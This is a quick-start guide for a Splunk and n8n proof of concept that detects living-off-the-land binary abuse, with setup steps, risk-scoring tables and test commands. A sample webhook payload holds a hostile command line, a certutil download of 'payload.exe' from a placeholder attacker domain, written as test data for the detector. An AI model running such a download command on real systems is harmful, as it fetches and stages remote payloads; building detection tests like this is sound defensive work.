# LOTL Detection POC - Quick Start Guide

Get up and running in 5 minutes.

## Prerequisites

- Splunk Enterprise or Splunk Cloud
- Admin access to upload lookups and create alerts
- (Optional) n8n instance for distributed architecture

---

## 📁 Step 1: Create Index

```
Settings → Indexes → New Index
Name: lotl_poc
```

For n8n integration, also create:
```
Name: lotl_alerts
```

---

## 📤 Step 2: Upload Lookups

Go to: `Settings → Lookups → Lookup table files → Add new`

Upload all files from the `lookups/` folder:

| File | Records | Purpose |
|------|---------|---------|
| ✅ lolbins.csv | 20 | LOLBin identification |
| ✅ signature_scores.csv | 12 | Malicious patterns |
| ✅ parent_child_anomalies.csv | 19 | Process tree anomalies |
| ✅ assets.csv | 23 | Host context |
| ✅ identities.csv | 20 | User context |
| ✅ baseline_stats.csv | 43 | Statistical baselines |
| ✅ change_windows.csv | 2 | Maintenance windows |
| ✅ threat_intel.csv | 20 | IOC matching |

---

## 📊 Step 3: Upload Test Events

```
Settings → Add Data → Upload
File: data/sysmon_events.csv
Sourcetype: csv
Index: lotl_poc
```

**Important:** After upload, normalize the host field:
```spl
index=lotl_poc | eval dest_host=host | collect index=lotl_poc
```

---

## 🚀 Step 4: Run Detection

### Option A: Splunk-Only

Copy and run the search from `workflows/splunk/full_search.spl`

### Option B: Splunk + n8n

1. Import `workflows/n8n/lotl_detection_workflow.json` into n8n
2. Configure Splunk webhook alert (see `workflows/splunk/SPLUNK_WEBHOOK_SETUP.md`)
3. Activate the n8n workflow

---

## ✅ Verify It's Working

```spl
``` Check data loaded ```
index=lotl_poc | stats count
``` Expected: ~3,776 events ```

``` Check signatures working ```
index=lotl_poc certutil urlcache | stats count
``` Expected: 1+ events ```

``` Check TI matching ```
index=lotl_poc "malicious-domain.com" | stats count
``` Expected: 1+ events ```
```

---

## 🎯 Expected Results

### Top Alerts (ESCALATE_IR)

| Host | User | Binary | Risk | Why |
|------|------|--------|------|-----|
| DC01 | admin.david | ntdsutil.exe | 350 | Sig(80) + DC(×2) |
| WS003 | user.yael | powershell.exe | 160 | Sig(95) + PC(50) |
| WS005 | user.noa | certutil.exe | 170 | Sig(60) + TI(70) |
| WS012 | user.tal | mshta.exe | 170 | Sig(60) + TI(70) |

---

## 📋 12 Detection Checks Summary

| # | Check | Risk | Purpose |
|---|-------|------|---------|
| 1 | LOLBin ID | Filter | Only analyze LOTL binaries |
| 2 | Signature | +40-80 | Known-bad patterns (stackable) |
| 3 | Parent-Child | +40-50 | Suspicious process trees |
| 4 | Renamed | +50 | Masquerading detection |
| 5 | Host Context | +0-30, ×2 | Asset criticality |
| 6 | User Context | +0-35 | Privilege evaluation |
| 7 | Time Context | -10 to +15 | Off-hours detection |
| 8 | Path Context | +0-20 | Suspicious directories |
| 9 | Cmd Length | +0-25 | Obfuscation detection |
| 10 | Statistics | +0-25 | Baseline deviation |
| 11 | Threat Intel | +0-70 | IOC matching |
| 12 | Aggregation | Decision | Final risk + action |

---

## 🚦 Risk Thresholds

| Risk Score | Action | Color |
|------------|--------|-------|
| ≥100 | ESCALATE_IR | 🔴 |
| 70-99 | TIER2_INVESTIGATE | 🟠 |
| 40-69 | TIER1_INVESTIGATE | 🟡 |
| 20-39 | TIER1_REVIEW | 🔵 |
| <20 | AUTO_CLOSE | 🟢 |

---

## 🧪 Quick Test Commands

### Test n8n Webhook
```bash
curl -X POST http://localhost:5678/webhook/lotl-detection \
  -H "Content-Type: application/json" \
  -d '{
    "result": {
      "host": "DC01",
      "User": "CORP\\administrator",
      "Image": "C:\\Windows\\System32\\certutil.exe",
      "binary_name": "certutil.exe",
      "CommandLine": "certutil.exe -urlcache -split -f http://evil.com/payload.exe",
      "ParentImage": "C:\\Windows\\System32\\cmd.exe",
      "lolbin_category": "download",
      "risk_base": 25
    }
  }'
```

### Test Splunk API
```bash
curl -k -X POST "https://localhost:8089/services/receivers/simple?index=lotl_alerts&sourcetype=lotl:detection:result&source=n8n:lotl_workflow" \
  -H "Authorization: Bearer YOUR_TOKEN_HERE" \
  -d '{"test": "hello", "severity": "INFO"}'
```

---

## 📂 Key Files Reference

```
lotl-detection-poc/
├── lookups/                    # Upload all to Splunk
│   └── *.csv
├── workflows/
│   ├── splunk/
│   │   ├── full_search.spl     # All-in-one detection
│   │   └── simplified_search.spl # For n8n integration
│   └── n8n/
│       └── lotl_detection_workflow.json
├── dashboards/
│   ├── splunk_dashboard.xml    # Classic dashboard
│   └── splunk_dashboard_studio.json # Studio version
└── data/
    └── sysmon_events.csv       # Test data
```

---

## 🔧 Troubleshooting

| Issue | Solution |
|-------|----------|
| No results | Check lookups are uploaded and named correctly |
| Risk = 0 | Verify field names match (case-sensitive) |
| Webhook fails | Check n8n is running and URL is correct |
| Auth errors | Verify Splunk token is valid |

See main [README.md](../README.md#troubleshooting) for detailed troubleshooting.

---

## 📚 Next Steps

1. **Customize lookups** for your environment (assets, identities)
2. **Import dashboards** from `dashboards/` folder
3. **Create alerts** for automated response
4. **Integrate with SOAR** using provided playbooks

---

*Ready to detect! 🎯*
